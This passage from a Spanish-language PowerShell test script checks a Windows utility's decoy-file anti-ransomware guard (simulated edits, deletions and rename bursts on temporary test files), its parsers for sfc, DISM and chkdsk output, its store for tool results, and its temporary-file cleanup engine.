    1..6 | ForEach-Object { Add-Content (Join-Path $gR "act$_.txt") 'cambio' }
    Start-Sleep -Milliseconds 2500
    Check 'Borrado sin actividad: no se recrea antes de decidir' ((-not (Test-Path $gc)) -and $guard.PendingDeleteCount -ge 1)
    Check 'Borrado sin actividad (otros borrados no cuentan): se recrea sin alarma' ((Wait-Until { Test-Path $gc } 20000) -and (TrapAlarms $gc).Count -eq 0)
    Check 'Borrado enviado a la Papelera con actividad: se recrea sin alarma' ((Wait-Until { Test-Path $rTrap } 20000) -and (TrapAlarms $rTrap).Count -eq 0)

    # Borrado diferido: actividad que llega DESPUES del borrado, dentro de la ventana -> alarma.
    Remove-Item $dTrap -Force
    Start-Sleep -Milliseconds 1500
    $dEarly = (TrapAlarms $dTrap).Count
    1..6 | ForEach-Object { Add-Content (Join-Path $gD "act$_.txt") 'cifrado' }
    Check 'Borrado con actividad posterior en la ventana: alarma (decision diferida)' ($dEarly -eq 0 -and (Wait-Until { (TrapAlarms $dTrap).Count -ge 1 } 15000)) ("antes=$dEarly")
    Check 'Tras la alarma diferida la trampa se recrea' (Wait-Until { Test-Path $dTrap } 10000)

    $sampling0 = $guard.SamplingRuns
    $fs = [IO.File]::Open($gc, 'Open', 'ReadWrite', 'Read')
    try {
        # Flush(true): con Flush() Windows no notifica el cambio hasta cerrar el archivo.
        $fs.Write([byte[]](1..64), 0, 64); $fs.Flush($true)
        $got = Wait-Until { (TrapAlarms $gc).Count -gt 0 }
    } finally { $fs.Dispose() }
    Check 'Modificar una trampa produce alarma' $got
    $first = TrapAlarms $gc | Select-Object -First 1
    Check 'El culpable (PowerShell, firmado) no se corta: aviso' ($got -and $first.Action -eq 'aviso' -and $first.Pid -eq $PID) ($(if ($first) { [string]$first.Action + ' ' + $first.Pid }))
    Check 'Alarma por evento sin culpable no de confianza: se usa el muestreo' ($guard.SamplingRuns -gt $sampling0)
    Start-Sleep 1
    $n0 = @($guard.RecordedAlarms()).Count
    Set-Content (Join-Path $gRoot '!!!ClamGuard-no-tocar-OTRO.docx') 'y'; Start-Sleep 2
    Check 'Trampa de otro equipo: ignorada' (@($guard.RecordedAlarms()).Count -eq $n0)
    1..25 | ForEach-Object { $f = Join-Path $gRoot "f$_.jpg"; Set-Content $f 'z'; Rename-Item $f "f$_.jpg.locked" }
    Check 'Rafaga de cambios de extension: aviso' (Wait-Until { @($guard.RecordedAlarms() | Where-Object { $_.Signature -eq 'Heuristics.ClamGuard.Ransomware.Burst' }).Count -eq 1 })
    # Verificacion sin vigilantes: se para la guarda para que ningun evento llegue al hilo.
    $guard.Stop()
    $vTrap = $vRoots | ForEach-Object { Join-Path $_ $trapName }
    $n1 = @($guard.RecordedAlarms()).Count
    $sampling1 = $guard.SamplingRuns
    $fs = [IO.File]::Open($vTrap[0], 'Open', 'ReadWrite', 'ReadWrite'); try { $fs.Write([byte[]](1..64), 0, 64) } finally { $fs.Dispose() }
    $guard.VerifyNow($false)
    $va = TrapAlarms $vTrap[0]
    Check 'Verificacion: trampa modificada sin evento da alarma' (@($guard.RecordedAlarms()).Count -gt $n1 -and $va.Count -ge 1 -and $va[0].Signature -eq 'Heuristics.ClamGuard.Ransomware.Suspected' -and $va[0].Action -eq 'aviso')
    Check 'Verificacion: sin culpable en Restart Manager no se muestrea ni se corta' ($guard.SamplingRuns -eq $sampling1 -and $va.Count -ge 1 -and $va[0].Pid -eq 0)
    Remove-Item $vTrap[1] -Force
    $n2 = @($guard.RecordedAlarms()).Count
    $guard.VerifyNow($true)
    Check 'Verificacion tras desbordamiento: trampa borrada da alarma' ((TrapAlarms $vTrap[1]).Count -ge 1 -and @($guard.RecordedAlarms()).Count -gt $n2)
    Check 'Verificacion tras desbordamiento: la trampa se recrea' (Test-Path $vTrap[1])
    Check 'Verificacion tras desbordamiento: sin muestreo' ($guard.SamplingRuns -eq $sampling1)
    Remove-Item $vTrap[2] -Force
    $n3 = @($guard.RecordedAlarms()).Count
    $guard.VerifyNow($false)
    Check 'Verificacion periodica: trampa borrada se recrea sin alarma' ((Test-Path $vTrap[2]) -and @($guard.RecordedAlarms()).Count -eq $n3)
    # Trampa bloqueada en exclusiva: ilegible, ni alarma ni recreacion; cuando se lee distinta, alarma.
    $n4 = @($guard.RecordedAlarms()).Count
    $lk = [IO.File]::Open($vTrap[3], 'Open', 'ReadWrite', 'None')
    try {
        $guard.VerifyNow($false)
        $lockedQuiet = (@($guard.RecordedAlarms()).Count -eq $n4)
        $lk.SetLength(0); $lk.Write([byte[]](9..90), 0, 82)
    } finally { $lk.Dispose() }
    Check 'Trampa bloqueada en exclusiva: sin alarma y sin recrear' ($lockedQuiet -and (Test-Path $vTrap[3]))
    $guard.VerifyNow($false)
    Check 'Bloquear y luego cifrar: al poder leerla distinta, alarma' ((TrapAlarms $vTrap[3]).Count -ge 1)
    $cfg.AntiRansomwareEnabled = $false; $guard.UpdateRoots($gl)
    Check 'Al desactivar se borran las trampas' (-not (Test-Path $gc))

    # Corte (simulado): guardas de prueba que no confian en nadie; anotan, nunca cortan.
    # El propio PowerShell tiene la trampa abierta (sin compartir borrado) y Restart Manager lo encuentra.
    $kcfg = New-Object ClamGuard.AppSettings
    $kOk = Join-Path $work 'guardK1'; $kBad = Join-Path $work 'guardK2'
    New-Item -ItemType Directory $kOk, $kBad -Force | Out-Null
    $gk = [ClamGuard.RansomwareGuard]::ForTesting($kcfg, $cts.Token, (Join-Path $work 'gk-canaries.txt'))
    $gf = [ClamGuard.RansomwareGuard]::ForTesting($kcfg, $cts.Token, (Join-Path $work 'gf-canaries.txt'))
    $gk.TrustNothingForTesting(); $gf.TrustNothingForTesting(); $gf.KillSucceedsForTesting = $false
    $kl = New-Object 'System.Collections.Generic.List[string]'; $kl.Add($kOk); $gk.UpdateRoots($kl); $gk.Stop()
    $fl = New-Object 'System.Collections.Generic.List[string]'; $fl.Add($kBad); $gf.UpdateRoots($fl); $gf.Stop()
    $kTrap = Join-Path $kOk $trapName; $fTrap = Join-Path $kBad $trapName
    $me = [ClamGuard.CulpritFinder]::Identify($PID)
    $h1 = [IO.File]::Open($kTrap, 'Open', 'ReadWrite', 'ReadWrite')
    try {
        $h1.Write([byte[]](1..64), 0, 64); $h1.Flush($true)
        $gk.VerifyNow($false); $gk.VerifyNow($false)
    } finally { $h1.Dispose() }
    $kc = @($gk.RecordedAlarms() | Where-Object { $_.Action -eq 'cortado' })
    Check 'Culpable no de confianza (Restart Manager): se corta' ($kc.Count -ge 1 -and $kc[0].Pid -eq $PID)
    Check 'El corte lleva la misma ruta y hora de inicio comprobadas' ($kc.Count -ge 1 -and $kc[0].ImagePath -eq $me.Image -and $kc[0].ProcessStartTime -eq $me.StartTime)
    Check 'Corte confirmado: el mismo proceso no se vuelve a cortar' ($kc.Count -eq 1) ("cortes=" + $kc.Count)
    $h2 = [IO.File]::Open($fTrap, 'Open', 'ReadWrite', 'ReadWrite')
    try {
        $h2.Write([byte[]](1..64), 0, 64); $h2.Flush($true)
        $gf.VerifyNow($false); $gf.VerifyNow($false)
    } finally { $h2.Dispose() }
    $fc = @($gf.RecordedAlarms() | Where-Object { $_.Pid -eq $PID })
    Check 'Corte no confirmado: aviso "No se pudo detener el proceso", no cortado' ($fc.Count -ge 1 -and $fc[0].Action -eq 'aviso' -and $fc[0].Detail -like 'No se pudo detener*' -and @($gf.RecordedAlarms() | Where-Object { $_.Action -eq 'cortado' }).Count -eq 0)
    Check 'Corte no confirmado: la siguiente alarma lo reintenta' ($fc.Count -eq 2) ("intentos=" + $fc.Count)
    $kcfg.AntiRansomwareEnabled = $false; $gk.UpdateRoots($kl); $gf.UpdateRoots($fl)
} catch {
    Check 'Orquestador: sin excepciones' $false ($_.Exception.Message)
} finally {
    if ($guard) { $guard.Stop() }
    if ($gk) { $gk.Stop() }
    if ($gf) { $gf.Stop() }
    $cts.Cancel()
}

Section 'Anti-ransomware: interfaz'
# (ASCII: el script se lee sin BOM; la o con tilde se compone aparte)
[ClamGuard.L10n]::Load('en')
Check 'Casilla anti-ransomware traducida' ([ClamGuard.L10n]::Tr(('Protecci' + [char]0xF3 + 'n anti-ransomware (archivos trampa): corta el programa que intente cifrarlos.')) -eq 'Anti-ransomware protection (decoy files): stops the program that tries to encrypt them.')
[ClamGuard.L10n]::Load('es-ES')

Section 'Herramientas: interpretes'
# ASCII: {a} {e} {i} {o} {u} {n} se sustituyen por las letras con tilde o la enie.
function Es([string]$s) {
    return $s.Replace('{a}', [string][char]0xE1).Replace('{e}', [string][char]0xE9).Replace('{i}', [string][char]0xED).Replace('{o}', [string][char]0xF3).Replace('{u}', [string][char]0xFA).Replace('{n}', [string][char]0xF1)
}
Check 'Version 1.5.2' ([ClamGuard.AppPaths]::ProductVersion -eq '1.5.2') ([ClamGuard.AppPaths]::ProductVersion)
Check 'ToolResultsFile en la carpeta de datos' ([ClamGuard.AppPaths]::ToolResultsFile -eq (Join-Path $env:CLAMGUARD_DATA 'tools.json')) ([ClamGuard.AppPaths]::ToolResultsFile)

$TO = [ClamGuard.ToolOutcome]
Check 'ParsePercent: "Verification 42% complete."' ([ClamGuard.ToolParsers]::ParsePercent('Verification 42% complete.') -eq 42)
Check 'ParsePercent: barra de DISM con decimales' ([ClamGuard.ToolParsers]::ParsePercent('[=====                      42.3%                          ]') -eq 42)
Check 'ParsePercent: "42 % completado"' ([ClamGuard.ToolParsers]::ParsePercent('42 % completado') -eq 42)
Check 'ParsePercent: 100.0%' ([ClamGuard.ToolParsers]::ParsePercent('[==========================100.0%==========================]') -eq 100)
Check 'ParsePercent: chkdsk usa el total (ultimo porcentaje)' ([ClamGuard.ToolParsers]::ParsePercent('Progress: 10 of 100 done; Stage: 55%; Total: 30%; ETA: 0:00:10') -eq 30)
Check 'ParsePercent: linea sin porcentaje = -1' ([ClamGuard.ToolParsers]::ParsePercent((Es 'Comenzando la fase de comprobaci{o}n del examen del sistema.')) -eq -1)
Check 'ParsePercent: null = -1' ([ClamGuard.ToolParsers]::ParsePercent($null) -eq -1)

$summaries = New-Object 'System.Collections.Generic.List[string]'
function Report($r) { if ($r -and $r.Summary) { [void]$summaries.Add($r.Summary) }; return $r }

$sfcHead = "Beginning system scan.  This process will take some time.`r`n`r`nBeginning verification phase of system scan.`r`nVerification 100% complete.`r`n`r`n"
$sfcHeadEs = Es "Comenzando el examen del sistema. Este proceso tardar{a} cierto tiempo.`r`n`r`nComenzando la fase de comprobaci{o}n del examen del sistema.`r`nComprobaci{o}n 100% completada.`r`n`r`n"
$r = Report ([ClamGuard.ToolParsers]::Sfc(0, $sfcHead + 'Windows Resource Protection did not find any integrity violations.', $false))
Check 'Sfc en: sin infracciones = Ok' ($r.Outcome -eq $TO::Ok) $r.Outcome
Check 'Sfc: Detail es la salida completa' ($r.Detail -like 'Beginning system scan.*integrity violations.' -and $r.ExitCode -eq 0)
$r = Report ([ClamGuard.ToolParsers]::Sfc(0, $sfcHeadEs + (Es 'Protecci{o}n de recursos de Windows no encontr{o} ninguna infracci{o}n de integridad.'), $false))
Check 'Sfc es: sin infracciones = Ok' ($r.Outcome -eq $TO::Ok) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(0, $sfcHead + "Windows Resource Protection did not find any integrity`r`nviolations.", $false))
Check 'Sfc: frase partida en dos lineas = Ok' ($r.Outcome -eq $TO::Ok) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(0, $sfcHead + "Windows Resource Protection found corrupt files and successfully repaired them.`r`nFor online repairs, details are included in the CBS log file located at`r`nwindir\Logs\CBS\CBS.log.", $false))
Check 'Sfc en: reparadas = FixedProblems' ($r.Outcome -eq $TO::FixedProblems) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(0, $sfcHeadEs + (Es "Protecci{o}n de recursos de Windows encontr{o} archivos da{n}ados y los repar{o} correctamente.`r`nLos detalles se incluyen en CBS.Log windir\Logs\CBS\CBS.log."), $false))
Check 'Sfc es: reparadas = FixedProblems' ($r.Outcome -eq $TO::FixedProblems) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(0, $sfcHead + "Windows Resource Protection found corrupt files but was unable to fix some of them.`r`nFor online repairs, details are included in the CBS log file.", $false))
Check 'Sfc en: no se pudieron reparar = ProblemsNotFixed' ($r.Outcome -eq $TO::ProblemsNotFixed) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(0, $sfcHeadEs + (Es 'Protecci{o}n de recursos de Windows encontr{o} archivos da{n}ados pero no pudo reparar algunos de ellos.'), $false))
Check 'Sfc es: no se pudieron reparar = ProblemsNotFixed' ($r.Outcome -eq $TO::ProblemsNotFixed) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(1, "Another servicing or repair operation is currently running.`r`nWait for this to finish and run sfc again.", $false))
Check 'Sfc en: otra operacion en marcha = AlreadyRunning' ($r.Outcome -eq $TO::AlreadyRunning) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(1, (Es "Hay otra operaci{o}n de mantenimiento o reparaci{o}n en ejecuci{o}n.`r`nEspere a que finalice y vuelva a ejecutar sfc."), $false))
Check 'Sfc es: otra operacion en marcha = AlreadyRunning' ($r.Outcome -eq $TO::AlreadyRunning) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(1, "There is a system repair pending which requires reboot to complete.  Restart Windows and run sfc again.", $false))
Check 'Sfc en: reparacion pendiente = AlreadyRunning' ($r.Outcome -eq $TO::AlreadyRunning) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(1, (Es 'Hay una reparaci{o}n del sistema pendiente que requiere reiniciar para completarse. Reinicie Windows y vuelva a ejecutar sfc.'), $false))
Check 'Sfc es: reparacion pendiente = AlreadyRunning' ($r.Outcome -eq $TO::AlreadyRunning) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(1, 'Verification 37% complete.', $true))
Check 'Sfc cancelado = Canceled' ($r.Outcome -eq $TO::Canceled) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(0, 'Verification 100% complete.', $false))
Check 'Sfc sin frase final y codigo 0 = Unknown' ($r.Outcome -eq $TO::Unknown) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Sfc(-1, 'No se pudo iniciar sfc.exe', $false))
Check 'Sfc sin frase y codigo de error = Failed' ($r.Outcome -eq $TO::Failed) $r.Outcome

$dismOk = "Deployment Image Servicing and Management tool`r`nVersion: 10.0.19041.3636`r`n`r`nImage Version: 10.0.19045.5131`r`n`r`n[==========================100.0%==========================] The restore operation completed successfully.`r`nThe operation completed successfully."
$r = Report ([ClamGuard.ToolParsers]::Dism(0, $dismOk, $false))
Check 'Dism codigo 0 = Ok' ($r.Outcome -eq $TO::Ok) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Dism(-2146498529, "[===========                84.0%                         ]`r`n`r`nError: 0x800f081f`r`n`r`nThe source files could not be found.", $false))
Check 'Dism 0x800f081f = ProblemsNotFixed' ($r.Outcome -eq $TO::ProblemsNotFixed) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Dism(87, "Error: 87`r`n`r`nThe restorehealth option is unknown.", $false))
Check 'Dism codigo distinto de 0 = Failed' ($r.Outcome -eq $TO::Failed) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Dism(3010, "The restore operation completed successfully.`r`nThe operation completed successfully.`r`nRestart Windows to complete this operation.", $false))
Check 'Dism 3010 = FixedProblems (pide reiniciar)' ($r.Outcome -eq $TO::FixedProblems) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Dism(-1, '[=====     10.0%     ]', $true))
Check 'Dism cancelado = Canceled' ($r.Outcome -eq $TO::Canceled) $r.Outcome

$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(0, "The type of the file system is NTFS.`r`nStage 1: Examining basic file system structure ...`r`n`r`nWindows has scanned the file system and found no problems.`r`nNo further action is required.", $false))
Check 'ChkdskScan en codigo 0 = Ok' ($r.Outcome -eq $TO::Ok) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(0, (Es "El tipo del sistema de archivos es NTFS.`r`nWindows examin{o} el sistema de archivos y no encontr{o} problemas.`r`nNo se requieren m{a}s acciones."), $false))
Check 'ChkdskScan es codigo 0 ("no encontro problemas") = Ok' ($r.Outcome -eq $TO::Ok) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(3, "Windows has scanned the file system and found problems.`r`nRun CHKDSK with the /spotfix option to fix the problems.", $false))
Check 'ChkdskScan en "/scan found problems" = NeedsOfflineRepair' ($r.Outcome -eq $TO::NeedsOfflineRepair) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(3, "Windows has found problems that must be fixed offline.`r`nPlease run `"chkdsk /spotfix`" to fix the issues.", $false))
Check 'ChkdskScan en "run chkdsk /spotfix" = NeedsOfflineRepair' ($r.Outcome -eq $TO::NeedsOfflineRepair) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(3, (Es "Windows examin{o} el sistema de archivos y encontr{o} problemas.`r`nEjecute `"chkdsk /spotfix`" para corregirlos."), $false))
Check 'ChkdskScan es "encontro problemas" = NeedsOfflineRepair' ($r.Outcome -eq $TO::NeedsOfflineRepair) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(3, 'Cannot open volume for direct access.', $false))
Check 'ChkdskScan codigo 3 sin texto claro = Unknown (sin reparacion)' ($r.Outcome -eq $TO::Unknown) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(3, '', $false))
Check 'ChkdskScan codigo 3 sin salida = Unknown' ($r.Outcome -eq $TO::Unknown) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(1, "Windows has made corrections to the file system.`r`nNo further action is required.", $false))
Check 'ChkdskScan codigo 1 = FixedProblems' ($r.Outcome -eq $TO::FixedProblems) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::ChkdskScan(0, 'Stage 1', $true))
Check 'ChkdskScan cancelado = Canceled' ($r.Outcome -eq $TO::Canceled) $r.Outcome

$r = Report ([ClamGuard.ToolParsers]::Generic(0, "Windows IP Configuration`r`n`r`nSuccessfully flushed the DNS Resolver Cache.", $false))
Check 'Generic codigo 0 = Ok' ($r.Outcome -eq $TO::Ok) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Generic(1, 'The requested operation requires elevation.', $false))
Check 'Generic codigo 1 = Failed' ($r.Outcome -eq $TO::Failed) $r.Outcome
$r = Report ([ClamGuard.ToolParsers]::Generic(0, '', $true))
Check 'Generic cancelado = Canceled' ($r.Outcome -eq $TO::Canceled) $r.Outcome

$enDict = $serializer.Deserialize([IO.File]::ReadAllText((Join-Path $root 'lang\en.json'), [Text.Encoding]::UTF8), [System.Collections.Generic.Dictionary[string,string]])
$untranslated = @($summaries | Sort-Object -Unique | Where-Object { -not $enDict.ContainsKey($_) })
Check 'Todos los resumenes tienen traduccion en en.json' ($summaries.Count -gt 0 -and $untranslated.Count -eq 0) (($untranslated | Select-Object -First 3) -join ' / ')
$nonSpanish = @($summaries | Where-Object { $_ -notmatch '[a-z]' })
Check 'Los resumenes son frases' ($nonSpanish.Count -eq 0)

# Ejecucion con codificacion elegida (cmd /u escribe UTF-16LE); nunca herramientas reales.
$uniText = Es 'Protecci{o}n de recursos {n}'
$pr = [ClamGuard.Proc]::RunStreaming('cmd.exe', ('/u /c echo ' + $uniText), $null, 30000, [Threading.CancellationToken]::None, $null, $null, $false, [Text.Encoding]::Unicode)
Check 'RunStreaming lee UTF-16LE con Encoding.Unicode' ($pr.Output -eq $uniText) $pr.Output
$pr2 = [ClamGuard.Proc]::RunStreaming('cmd.exe', '/c echo hola', $null, 30000, [Threading.CancellationToken]::None, $null, $null, $false)
Check 'RunStreaming sin codificacion sigue igual (UTF-8)' ($pr2.Output -eq 'hola') $pr2.Output
$runner = New-Object ClamGuard.RealToolRunner
Check 'RealToolRunner implementa IToolRunner' ($runner -is [ClamGuard.IToolRunner])
$runLines = New-Object 'System.Collections.Generic.List[string]'
# onLine llega desde otro hilo: un scriptblock no tiene runspace alli, se usa List.Add.
$onLine = [Delegate]::CreateDelegate([Action[string]], $runLines, 'Add')
$pr3 = $runner.Run('cmd.exe', ('/u /c echo ' + $uniText), [Text.Encoding]::Unicode, 30000, [Threading.CancellationToken]::None, $onLine)
Check 'RealToolRunner pasa cada linea a onLine' ($pr3.ExitCode -eq 0 -and $runLines.Count -eq 1 -and $runLines[0] -eq $uniText) ($runLines -join ' | ')
Check 'EncodingFor: sfc usa UTF-16LE' ([ClamGuard.RealToolRunner]::EncodingFor('sfc.exe').CodePage -eq 1200)
Check 'EncodingFor: DISM usa la pagina OEM' ([ClamGuard.RealToolRunner]::EncodingFor('DISM.exe').CodePage -eq [Globalization.CultureInfo]::CurrentCulture.TextInfo.OEMCodePage)

$TRS = [ClamGuard.ToolResultStore]
$whenS = [DateTime]::MinValue; $sumS = $null; $bytesS = [long]0
Check 'ToolResultStore: sin datos, TryGet = false' (-not $TRS::TryGet('sfc', [ref]$whenS, [ref]$sumS))
$t1 = [DateTime]::SpecifyKind([DateTime]'2026-12-09T10:20:30', 'Utc')
$sfcSummary = Es 'Windows no encontr{o} problemas en los archivos del sistema.'
$TRS::Save('sfc', $t1, $sfcSummary)
$ok = $TRS::TryGet('sfc', [ref]$whenS, [ref]$sumS)
Check 'ToolResultStore: guarda y lee (fecha UTC y resumen con tildes)' ($ok -and $whenS -eq $t1 -and $whenS.Kind -eq 'Utc' -and $sumS -eq $sfcSummary) ("$ok $whenS $sumS")
Check 'ToolResultStore: escribe tools.json' (Test-Path (Join-Path $env:CLAMGUARD_DATA 'tools.json'))
$t2 = $t1.AddHours(1)
$TRS::SaveCleanup($t2, [long]123456789012)
$ok = $TRS::TryGetCleanup([ref]$whenS, [ref]$bytesS)
Check 'ToolResultStore: limpieza guarda bytes liberados' ($ok -and $whenS -eq $t2 -and $bytesS -eq 123456789012) ("$ok $whenS $bytesS")
$TRS::Save('dns', $t2, 'x')
Check 'ToolResultStore: guardar otra clave conserva las demas' ($TRS::TryGet('sfc', [ref]$whenS, [ref]$sumS) -and $sumS -eq $sfcSummary)
Check 'ToolResultStore: claves conocidas' ((@($TRS::Keys) -join ',') -eq 'cleanup,sfc,dism,chkdsk,defrag,dns,winsock') (@($TRS::Keys) -join ',')
[IO.File]::WriteAllText([ClamGuard.AppPaths]::ToolResultsFile, '{ esto no es JSON [[[')
$threw = $false; $ok = $true; $okC = $true
try { $ok = $TRS::TryGet('sfc', [ref]$whenS, [ref]$sumS); $okC = $TRS::TryGetCleanup([ref]$whenS, [ref]$bytesS) } catch { $threw = $true }
Check 'ToolResultStore: archivo danado, TryGet = false sin excepcion' (-not $threw -and -not $ok -and -not $okC)
$TRS::Save('sfc', $t1, $sfcSummary)
Check 'ToolResultStore: tras un archivo danado se puede volver a guardar' ($TRS::TryGet('sfc', [ref]$whenS, [ref]$sumS) -and $sumS -eq $sfcSummary)

Section 'Herramientas: limpieza'
$CK = [ClamGuard.CleanupKind]
function New-CgFile([string]$path, [int]$size) {
    $dir = Split-Path -Parent $path
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
    [IO.File]::WriteAllBytes($path, (New-Object byte[] $size))
}
function New-CgRoots {
    $r = New-Object ClamGuard.CleanupRoots
    $r.WindowsTemp = New-Object 'System.Collections.Generic.List[string]'
    $r.UserTemp = New-Object 'System.Collections.Generic.List[string]'
    $r.UpdateCache = New-Object 'System.Collections.Generic.List[string]'
    $r.Thumbnails = New-Object 'System.Collections.Generic.List[string]'
    $r.ErrorReports = New-Object 'System.Collections.Generic.List[string]'
    return $r
}
function New-CgEngine($roots) {
    $e = New-Object ClamGuard.CleanupEngine -ArgumentList (,$roots)
    $e.RecycleBinSize = [Func[long]]{ [long]0 }
    $e.EmptyRecycleBin = [Func[bool]]{ $true }
    $e.StopUpdateService = [Func[bool]]{ $false }
    $e.StartUpdateService = [Action]{ }
    # Los archivos de prueba se acaban de crear: sin edad minima (hay pruebas propias de la edad).
    $e.MinimumAge = [TimeSpan]::Zero
    return $e
}
function Get-CgCat($cats, $kind) { return @($cats | Where-Object { $_.Kind -eq $kind })[0] }
$noToken = [Threading.CancellationToken]::None
$noProgress = [Action[string]]{ param($s) }

$cgBase = Join-Path $env:TEMP ('ClamGuardTest-cleanup-' + [Guid]::NewGuid().ToString('N'))
$cgLink = $null
$cgLink2 = $null
$cgLocked = $null
try {
    New-Item -ItemType Directory -Path $cgBase | Out-Null
    $wt = Join-Path $cgBase 'wintemp'; $ut = Join-Path $cgBase 'user1'; $uc = Join-Path $cgBase 'update'
    $th = Join-Path $cgBase 'thumbs'; $er = Join-Path $cgBase 'wer'
    New-CgFile (Join-Path $wt 'a.tmp') 100
    New-CgFile (Join-Path $wt 'sub\deep\b.tmp') 200
    New-CgFile (Join-Path $ut 'c.tmp') 50
    New-CgFile (Join-Path $uc 'd.bin') 1000
    New-CgFile (Join-Path $th 'thumbcache_32.db') 10
    New-CgFile (Join-Path $th 'iconcache_32.db') 20
    New-CgFile (Join-Path $th 'sub\thumbcache_64.db') 40
    New-CgFile (Join-Path $er 'e.wer') 5
    $roots = New-CgRoots
    $roots.WindowsTemp.Add($wt); $roots.UserTemp.Add($ut); $roots.UpdateCache.Add($uc)
    $roots.Thumbnails.Add($th); $roots.ErrorReports.Add($er)
    $eng = New-CgEngine $roots
    $eng.RecycleBinSize = [Func[long]]{ [long]12345 }
    $cats = $eng.Analyze($noToken)
    Check 'Limpieza: Analyze devuelve las seis categorias' ($cats.Count -eq 6) ($cats.Count)
    $c = Get-CgCat $cats $CK::WindowsTemp
    Check 'Limpieza: Analyze suma temporales de Windows' ($c.Bytes -eq 300 -and $c.Files -eq 2) ("$($c.Bytes) $($c.Files)")
    $c = Get-CgCat $cats $CK::UserTemp
    Check 'Limpieza: Analyze suma temporales de usuarios' ($c.Bytes -eq 50 -and $c.Files -eq 1) ("$($c.Bytes) $($c.Files)")
    $c = Get-CgCat $cats $CK::UpdateCache
    Check 'Limpieza: Analyze suma la cache de Update' ($c.Bytes -eq 1000 -and $c.Files -eq 1) ("$($c.Bytes) $($c.Files)")
    $c = Get-CgCat $cats $CK::Thumbnails
    Check 'Limpieza: Analyze de miniaturas solo cuenta thumbcache_*.db de la carpeta' ($c.Bytes -eq 10 -and $c.Files -eq 1) ("$($c.Bytes) $($c.Files)")
    $c = Get-CgCat $cats $CK::ErrorReports
    Check 'Limpieza: Analyze suma informes de errores' ($c.Bytes -eq 5 -and $c.Files -eq 1) ("$($c.Bytes) $($c.Files)")
    $c = Get-CgCat $cats $CK::RecycleBin
    Check 'Limpieza: Analyze usa RecycleBinSize para la papelera' ($c.Bytes -eq 12345) ("$($c.Bytes)")
    Check 'Limpieza: cada categoria tiene titulo' (@($cats | Where-Object { [string]::IsNullOrEmpty($_.Title) }).Count -eq 0)

    $sel = [ClamGuard.CleanupKind[]]@($CK::WindowsTemp, $CK::Thumbnails)
    $sum = $eng.Clean($sel, $noToken, $noProgress)
    Check 'Limpieza: Clean borra temporales de Windows' (-not (Test-Path (Join-Path $wt 'a.tmp')) -and -not (Test-Path (Join-Path $wt 'sub\deep\b.tmp')))
    Check 'Limpieza: Clean borra carpetas vacias pero no la raiz' (-not (Test-Path (Join-Path $wt 'sub')) -and (Test-Path $wt))
    Check 'Limpieza: Clean borra thumbcache_*.db y respeta otros archivos' (-not (Test-Path (Join-Path $th 'thumbcache_32.db')) -and (Test-Path (Join-Path $th 'iconcache_32.db')) -and (Test-Path (Join-Path $th 'sub\thumbcache_64.db')))
    Check 'Limpieza: Clean no toca lo no seleccionado' ((Test-Path (Join-Path $ut 'c.tmp')) -and (Test-Path (Join-Path $uc 'd.bin')) -and (Test-Path (Join-Path $er 'e.wer')))
    Check 'Limpieza: resumen de bytes y archivos' ($sum.BytesFreed -eq 310 -and $sum.FilesDeleted -eq 3 -and $sum.FilesSkipped -eq 0 -and -not $sum.Canceled) ("$($sum.BytesFreed) $($sum.FilesDeleted) $($sum.FilesSkipped) $($sum.Canceled)")

    # Archivo bloqueado y archivo de solo lectura
    $lk = Join-Path $cgBase 'locked'
    New-CgFile (Join-Path $lk 'busy.tmp') 30
    New-CgFile (Join-Path $lk 'free.tmp') 40
    New-CgFile (Join-Path $lk 'ro.tmp') 50
    [IO.File]::SetAttributes((Join-Path $lk 'ro.tmp'), [IO.FileAttributes]::ReadOnly)
    $cgLocked = [IO.File]::Open((Join-Path $lk 'busy.tmp'), 'Open', 'ReadWrite', 'None')
    $roots = New-CgRoots; $roots.UserTemp.Add($lk)
    $sum = (New-CgEngine $roots).Clean([ClamGuard.CleanupKind[]]@($CK::UserTemp), $noToken, $noProgress)
    $cgLocked.Dispose(); $cgLocked = $null
    Check 'Limpieza: archivo en uso se salta' ($sum.FilesSkipped -ge 1 -and (Test-Path (Join-Path $lk 'busy.tmp'))) ("$($sum.FilesSkipped)")
    Check 'Limpieza: el resto se borra (tambien solo lectura)' (-not (Test-Path (Join-Path $lk 'free.tmp')) -and -not (Test-Path (Join-Path $lk 'ro.tmp')) -and $sum.FilesDeleted -eq 2) ("$($sum.FilesDeleted)")

    # Union que apunta fuera de la raiz
    $jr = Join-Path $cgBase 'jroot'; $victim = Join-Path $cgBase 'victim'
    New-CgFile (Join-Path $victim 'keep.txt') 60
    New-CgFile (Join-Path $jr 'x.tmp') 10
    $cgLink = Join-Path $jr 'link'
    New-Junction $cgLink $victim
    $roots = New-CgRoots; $roots.WindowsTemp.Add($jr)
    $eng = New-CgEngine $roots
    $c = Get-CgCat ($eng.Analyze($noToken)) $CK::WindowsTemp
